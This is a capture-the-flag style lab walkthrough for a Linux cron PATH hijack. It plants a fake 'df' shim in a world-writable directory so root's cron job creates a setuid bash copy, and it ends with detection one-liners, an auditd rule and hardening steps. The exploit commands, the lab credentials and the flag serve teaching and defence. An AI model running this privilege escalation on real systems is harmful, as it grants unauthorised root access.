# C02 · Station D — Cron PATH Hijack

> **Chapter:** [[Chapter-02-Overview]] · **Host:** `hollow-backup-01` · **Foothold:** `labuser1 : password123`
> **Primitive:** plant a shim binary in a world-writable directory that sits *first* on root's cron `PATH`, where a bare command (`df`) is resolved.
> **Difficulty:** ★★☆☆

New to this format? Read [[How-A-Chapter-Works]] first, then come back. For the wider cron story, see [[Cron-Privesc-Reference]]. For the instant, no-wait cousin of this exact bug — same root cause, SUID instead of cron — see [[C01-Station-C-PATH-Hijack]].

---

## 1. Mission brief

Hollow's maintenance team added a one-line crontab that writes a disk-health report every minute. To "harden" it they set the job's own `PATH` — but they stuck a custom tool directory in front of the system ones, and left that directory world-writable. You never edit the script, you never touch the schedule. You put your own `df` in the writable directory that cron looks in *first*, and on the next tick root runs it.

---

## 2. Recon

You land as `labuser1`. Everything from here runs in that shell unless noted. The question on any cron box is always the same: **what runs on a schedule, and as whom?** For this station you narrow straight to the health-report drop-in.

```bash
cat /etc/cron.d/rtr-health
```

```text
PATH=/opt/maint/bin:/usr/bin:/bin
* * * * * root /usr/local/sbin/health-report.sh
```

Two lines, two very different roles. The first line is a **crontab environment assignment**. It is not a job — it's an `NAME=value` line that applies to every job *below it in the same file*. The second line is the job itself. Field by field:

| Field | Value | Meaning |
|-------|-------|---------|
| minute | `*` | every minute |
| hour | `*` | every hour |
| day of month | `*` | every day |
| month | `*` | every month |
| day of week | `*` | every weekday |
| **user** | `root` | **the job runs as root** |
| command | `/usr/local/sbin/health-report.sh` | what cron executes |

The schedule file is root-owned and `0644` — you can't change it. Also check that:

```bash
ls -la /etc/cron.d/rtr-health
```

```text
-rw-r--r-- 1 root root 72 ... /etc/cron.d/rtr-health
```

So far so locked. Follow what the job runs:

```bash
ls -la /usr/local/sbin/health-report.sh
cat /usr/local/sbin/health-report.sh
```

```text
-rwxr-xr-x 1 root root 83 ... /usr/local/sbin/health-report.sh
#!/bin/bash
# disk health report -- runs as root via cron
df -h > /var/log/rtr/disk.log 2>&1
```

| Field in the `ls` output | Meaning |
|---|---|
| `-rwxr-xr-x` | file, owner `rwx`, group `r-x`, other `r-x` — **not** writable by you. |
| `root root` | owned by root. |

Also locked. A beginner stops here — "the script is `0755`, nothing to see." But cron is only half the story. **What** it runs is the other half, and *how* it resolves the commands inside it is the third half. Look at that first line of the script body: `df -h > /var/log/rtr/disk.log 2>&1`. The command is `df`. Not `/usr/bin/df`. Not `/bin/df`. **Bare name.**

| Token in the script | Meaning |
|---|---|
| `df` | Bare command. The shell will resolve it by walking `PATH` left-to-right and running the first match. |
| `-h` | Human-readable sizes. |
| `>` | Redirect **stdout** to the file that follows. |
| `/var/log/rtr/disk.log` | Destination for the report. |
| `2>&1` | Redirect **stderr** (fd 2) to the same place as stdout (fd 1). So all output lands in one file. |

A bare command is a trust decision. `df` means "whatever my `PATH` says `df` is, right now, in this process." For an interactive shell that's harmless — your `PATH` is yours. For a cron job the `PATH` was set two lines earlier, in a crontab env-var line, and the first directory on it is `/opt/maint/bin`. Test it:

```bash
ls -ld /opt/maint/bin
```

```text
drwxrwxrwx 2 root root 4096 ... /opt/maint/bin
```

Nine `rwx` characters. That is mode `0777` — anybody on the box, labuser1 included, can create files inside `/opt/maint/bin`. Owner is still root, and the directory still sits *first* on the cron job's `PATH`. On a directory, **write** means create / delete / rename entries, and **execute** means traverse — you already have both.

```bash
id
```

```text
uid=1000(labuser1) gid=1000(labuser1) groups=1000(labuser1)
```

You, `uid=1000`, can drop a file called `df` into a directory that the shell will ask for a `df` from, as root, in under 60 seconds. That is the whole bug.

Before moving on, confirm the real `df` would have been found later on the same `PATH`:

```bash
which df
ls -la /usr/bin/df
```

```text
/usr/bin/df
-rwxr-xr-x 1 root root 93744 ... /usr/bin/df
```

Real `df` lives at `/usr/bin/df`, which is also on the cron `PATH` — second, after `/opt/maint/bin`. First match wins, and you own first.

---

## 3. The flaw

**The cron entry sets `PATH` with a world-writable directory first, and the job calls `df` by bare name — so the shell picks *your* `df` before the real one.**

---

## 4. The exploit

Three moves plant it. Two more collect root.

### 4a. Write the shim

```bash
cat > /opt/maint/bin/df <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash
EOF
```

| Token | What it does |
|---|---|
| `cat > /opt/maint/bin/df` | Create a file at that path, writing whatever comes next on stdin. The shell opens the file with `O_WRONLY|O_CREAT|O_TRUNC`. |
| `<<'EOF'` | Heredoc: read lines until a line that is exactly `EOF`. |
| single-quoted `'EOF'` | Suppress shell expansion inside the heredoc. `$`, backticks, and `!` stay literal — important if you ever embed a `$VAR`. |
| `#!/bin/bash` | Shebang. Tells the kernel's `execve` to launch `/bin/bash` and hand it this file as script. |
| `cp /bin/bash /tmp/rootbash` | The classic SUID-bash primitive: have root copy a bash binary somewhere you can read, so the copy is root-owned. |
| `&&` | Run the next command only if the previous one succeeded. |
| `chmod 6777 /tmp/rootbash` | Set setuid (4) + setgid (2) + rwxrwxrwx. The setuid bit on an executable means "run this as the file's owner" — which here is root. |

The payload (the `cp … && chmod …` line) is the universal cron/SUID move. It is explained digit by digit — `6777`, `-p`, `uid` vs `euid`, why `cp` into `/tmp`, why the destination must be root-owned — in [[C02-Station-A-Writable-Cron-Script]] §4. If any of that is unfamiliar, stop here and read §4 of Station A once, then come back. The rest of this page assumes you've seen it.

### 4b. Make the shim executable

```bash
chmod +x /opt/maint/bin/df
```

`+x` adds the execute bit for every class (owner/group/other). You don't need `+s` on the shim — the setuid bit will be set *by* the shim on `/tmp/rootbash`, not *on* the shim. The shim just needs to be a runnable script. Verify:

```bash
ls -la /opt/maint/bin/df
```

```text
-rwxr-xr-x 1 labuser1 labuser1 71 ... /opt/maint/bin/df
```

Owner is `labuser1` — that is fine. **The owner of the shim does not matter.** What matters is that root's cron shell is willing to `execve` the file (it is: `+x` is set) and that the `PATH` walk finds this file before `/usr/bin/df` (it does: `/opt/maint/bin` is first).

### 4c. Wait for the tick

Cron fires on minute boundaries. The longest you wait is 60 seconds; usually it's under 30.

```bash
sleep 65
ls -la /tmp/rootbash
```

```text
-rwsrwsrwx 1 root root 1446024 ... /tmp/rootbash
```

Owner `root`, size that of a bash binary, and the double **`s`** in the owner-execute and group-execute slots — setuid + setgid are on. Collect:

```bash
/tmp/rootbash -p
```

```text
rootbash-5.2# id
uid=1000(labuser1) gid=1000(labuser1) euid=0(root) egid=0(root) groups=0(root),1000(labuser1)
rootbash-5.2# cat /root/flag.txt
R2R{cr0n_runs_what_you_can_wr1te_m1nd_the_perms}
```

`euid=0(root)` is the kernel-checked UID on every `open`/`read`/`exec` syscall inside this shell. `cat /root/flag.txt` works because the permission check runs against that. Root, via your shim, did all the privileged work; you only ever wrote files.

---

## 5. Why it works (the mechanic)

Four facts stack:

1. **cron reads env-var lines from the crontab.** The POSIX cron format allows `NAME=value` assignments at the top of a file or between jobs. `vixie-cron` (and the Ubuntu default) honors them and exports them into the environment of the jobs that follow in the same file. So `PATH=/opt/maint/bin:/usr/bin:/bin` becomes the `PATH` of the shell that runs `health-report.sh`.
2. **The script runs with that `PATH` inherited.** `#!/bin/bash` launches bash with the cron-inherited environment. bash does not reset `PATH` on startup — it uses whatever its parent passed.
3. **Bare command names are resolved via `PATH`.** When bash sees `df` with no slash in it, it walks `PATH` left-to-right, calls `stat` on `dir/df` for each directory, and `execve`s the first hit. The first hit here is `/opt/maint/bin/df` — your shim.
4. **The shim runs as root.** Child processes inherit the parent's UID. cron forked as root; bash is root; the shim is root; `cp` and `chmod` run as root. The file `cp` writes is root-owned; `chmod 6777` applies to a root-owned file, which makes the setuid bit meaningful (setuid on a file owned by uid 1000 would only ever elevate you to uid 1000, i.e. yourself).

### Timeline

| Time | Who | What |
|-----:|-----|------|
| `T+0s` | labuser1 | `cat > /opt/maint/bin/df … EOF`, then `chmod +x`. File on disk, owned by labuser1, executable. |
| `T+0..60s` | cron (as root) | Waits for the next minute boundary. |
| `T+~60s` | cron (as root) | Reads `/etc/cron.d/rtr-health`, exports `PATH=/opt/maint/bin:/usr/bin:/bin`, `fork()` → `execve("/bin/bash", "/usr/local/sbin/health-report.sh")`. |
| `T+~60s` | bash (as root) | Parses `df -h > … 2>&1`. Walks `PATH`: first entry `/opt/maint/bin` has a file named `df` with `+x`. `execve("/opt/maint/bin/df", …)`. |
| `T+~60s` | your shim (as root) | `cp /bin/bash /tmp/rootbash` → root-owned copy. |
| `T+~60s` | your shim (as root) | `chmod 6777 /tmp/rootbash` → setuid + setgid + rwxrwxrwx. |
| `T+~61s` | labuser1 | `/tmp/rootbash -p` → shell with `euid=0`. |
| `T+~61s` | labuser1 | `cat /root/flag.txt` → `R2R{…}`. |

The whole trick is in the `PATH` walk at `T+~60s`. Every other beat is mechanical.

---

## 6. Pitfalls

Six snags that catch most operators once.

### 6a. `/tmp` has the sticky bit — you can't delete root's rootbash

```bash
ls -ld /tmp
```

```text
drwxrwxrwt 1 root root 4096 ... /tmp
```

The trailing **`t`** is the sticky bit (octal `1000`). On a directory, sticky means *only the file's owner (or root) may unlink or rename files inside it, regardless of directory write perms.* So after the cron fires, `/tmp/rootbash` belongs to root; `rm /tmp/rootbash` as labuser1 fails with `Operation not permitted`. Delete it from inside the new rootbash:

```bash
/tmp/rootbash -p -c 'rm -f /tmp/rootbash'
```

### 6b. `mkdir /tmp/rootbash` before the first tick turns rootbash into a directory

Readers who "prepare the path" burn themselves here. `cp SRC DEST` has three modes (6c). If you pre-create `/tmp/rootbash` as a directory, `cp /bin/bash /tmp/rootbash` copies *into* it — you end up with `/tmp/rootbash/bash`, not `/tmp/rootbash`. Then `chmod 6777 /tmp/rootbash` sets setuid on the **directory**, which is meaningless. Don't pre-create. Let `cp` make the file.

### 6c. `cp SRC DEST` semantics, from memory

Internalise this table or it will keep stepping on you:

| Situation of DEST | What `cp SRC DEST` does |
|-------------------|-------------------------|
| DEST does not exist | **Create** DEST as a file with SRC's contents. |
| DEST is an existing **file** | **Overwrite** DEST with SRC's contents. |
| DEST is an existing **directory** | **Copy** SRC *into* DEST → result is `DEST/<basename of SRC>`. |

The payload wants the first case.

### 6d. Stale rootbash from a prior station

If you worked [[C02-Station-A-Writable-Cron-Script]], [[C02-Station-B-Writable-Sourced-Config]] or [[C02-Station-C-Writable-Drop-Dir]] first, `/tmp/rootbash` may already be on disk. That's fine for proving root, but it lies about which station just worked — the file may be from the previous station and this station's shim may have failed silently (wrong shebang, missing `+x`, stray CR). Delete between stations and re-plant cleanly:

```bash
/tmp/rootbash -p -c 'rm -f /tmp/rootbash'
rm -f /opt/maint/bin/df      # from your labuser1 shell (you own the shim)
```

Then re-run the exploit and `ls -la /tmp/rootbash` right after the tick — fresh mtime proves *this* station fired.

### 6e. Bash drops privileges without `-p`

The spawned shell step is `/tmp/rootbash -p`, not `/tmp/rootbash`. When you `execve` a setuid-root program, the kernel sets `euid=0`. Bash on startup notices `euid != ruid` and, by default, resets `euid` back to `ruid` for safety — you'd get a shell as labuser1 and curse. `-p` ("privileged mode") disables that mitigation. Same story as [[C02-Station-A-Writable-Cron-Script]] §4c; carry the habit.

### 6f. `LD_PRELOAD` and writable-RPATH tricks don't rescue a bad SUID plan

If `/tmp/rootbash -p` doesn't give you `euid=0`, the problem is the plant, not the launcher. `LD_PRELOAD` and `LD_LIBRARY_PATH` are **scrubbed by the dynamic linker for setuid binaries** (the kernel sets `AT_SECURE=1` on any setuid `execve`, and `ld.so` drops dangerous env vars). Writable-RPATH substitution is also sanitised. Don't reach for them here. Check: is `/tmp/rootbash` actually root-owned and mode `6777`? If not, your shim didn't run — look at `/var/log/rtr/disk.log` for errors ("Permission denied", "bad interpreter") and fix the shim.

---

## 7. Blue team: detect

Two one-liners catch this exact bug class on any Linux box.

**Find world-writable directories on a privileged `PATH`:**

```bash
for p in $(grep -hE '^PATH=' /etc/crontab /etc/cron.d/* 2>/dev/null | cut -d= -f2- | tr ':' '\n' | sort -u); do
  [ -d "$p" ] && find "$p" -maxdepth 0 -perm -0002 -printf '%M %u:%g %p\n'
done
```

| Token | What it does |
|-------|--------------|
| `grep -hE '^PATH=' /etc/crontab /etc/cron.d/*` | pull every `PATH=` assignment from the system crontab and its drop-ins. `-h` suppresses the filename prefix; `-E` turns on extended regex. |
| `cut -d= -f2-` | keep everything after the first `=`. |
| `tr ':' '\n'` | split the colon-separated list onto one directory per line. |
| `sort -u` | de-duplicate. |
| `find "$p" -maxdepth 0` | look at the directory itself, not its contents. |
| `-perm -0002` | match modes where **at least** the `other-write` bit (`0002`) is set — world-writable. |
| `-printf '%M %u:%g %p\n'` | print mode-string, owner, group, path. |

Any match is a Station D waiting to happen.

**Grep cron-run scripts for bare commands:**

```bash
grep -RhE '^[^#]*\s(/[^ ]+)' /etc/crontab /etc/cron.d 2>/dev/null \
  | awk '{for (i=1;i<=NF;i++) if ($i ~ /^\//) print $i}' \
  | sort -u \
  | xargs -r grep -HnE '(^|[[:space:]|&;])(df|ps|gzip|tar|systemctl|service)([[:space:]]|$)' 2>/dev/null
```

Pull every absolute path mentioned in a crontab; grep each file for lines that start a word with a known bare tool name (`df`, `ps`, `gzip`, …) rather than an absolute path. Each hit is a script that needs an audit.

**auditd rule** for runtime detection — any `execve` of a binary under `/opt/maint/bin` with `euid=0` is a strong signal:

```text
-a always,exit -F arch=b64 -S execve -F euid=0 -F dir=/opt/maint/bin -k rtr_cron_path_hijack
```

Note the field is **`dir`**, not `path`. Auditd's `path` is an *exact* match against the syscall's path argument — since `/opt/maint/bin` is a directory, no `execve` is ever called with that literal path and the rule would never fire. `dir=/opt/maint/bin` matches any file execve'd anywhere inside that subtree, which is what you want. `-k` tags matching records so you can filter with `ausearch -k rtr_cron_path_hijack`. Pair with a `-w /opt/maint/bin -p wa -k rtr_cron_path_hijack` watch to catch the *plant* as well as the exec.

---

## 8. Blue team: fix

Two commands close this specific hole:

```bash
chown root:root /opt/maint/bin
chmod 0755 /opt/maint/bin
```

| Command | Final state |
|---------|-------------|
| `chown root:root` | owner and group both root; only root can create files inside. |
| `chmod 0755` | owner `rwx`, group `r-x`, other `r-x` — traversable and readable by everyone, writable only by root. |

Also fix the structural issues, not just the one directory:

- **Keep the cron `PATH` minimal and root-only.** Replace the env-var line with `PATH=/usr/local/sbin:/usr/sbin:/usr/bin:/sbin:/bin`. Every directory on it must be `root:root 0755` or stricter. A privileged `PATH` is a trust chain; don't hand links of it to service accounts.
- **Call externals by absolute path inside scripts.** `df` → `/usr/bin/df`. Grep every cron-run script for bare command names (`df`, `ps`, `gzip`, `tar`, `systemctl`, `service`) and replace them.
- **Reset `PATH` at the top of the script.** Defence in depth: `PATH=/usr/sbin:/usr/bin:/sbin:/bin` as the first line of `health-report.sh` makes the whole class harder to regress.
- **CI / monitoring rule.** No directory on a cron `PATH=` line may be group- or other-writable, and no cron-run script may call a bare command. Both checks are one-liners; wire them into the nightly compliance job.

---

## 9. What you learned

- **`PATH` lookup is first-match, left-to-right.** Every shell bare-command resolution — cron or interactive, SUID or not, root or you — walks the `PATH` in order and runs the first file it finds. A writable directory anywhere *before* the real tool's directory owns that name. This is the SUID flavour's [[C01-Station-C-PATH-Hijack]] and the timer flavour's Station D of Chapter 02. Same root cause, different trigger.
- **A narrow `PATH` is not hardening if the first directory is writable.** The admin who wrote `PATH=/opt/maint/bin:/usr/bin:/bin` thought they were being careful — "only these three directories, not the user's `PATH`." The order and the perms matter more than the length.
- **Trust flows into every input of a privileged process.** The script ([[C02-Station-A-Writable-Cron-Script]]), its sourced config ([[C02-Station-B-Writable-Sourced-Config]]), its drop directory ([[C02-Station-C-Writable-Drop-Dir]]), the `PATH` it inherits (this station), the filenames its wildcards expand to ([[C02-Station-E-Tar-Wildcard-Injection]]). Audit every input, not just the file at the end of the command field.
- **The universal payload is `cp /bin/bash /tmp/rootbash && chmod 6777`, then `/tmp/rootbash -p`.** Every cron station and most SUID stations end the same way. See [[C02-Station-A-Writable-Cron-Script]] §4 for the digit-by-digit and [[SUID-Privesc-Reference]] for the theory.
- **The defender question that unlocks the whole lab: *who can write what root trusts?*** Not just files — directories, `PATH`s, library search paths, config includes, drop-ins, wildcard targets. Carry that question into every chapter.

Next up: [[C02-Station-E-Tar-Wildcard-Injection]] — same ending (`rootbash -p`), but the writable thing is a *data directory* whose filenames become `tar` arguments. Filenames can be code too.
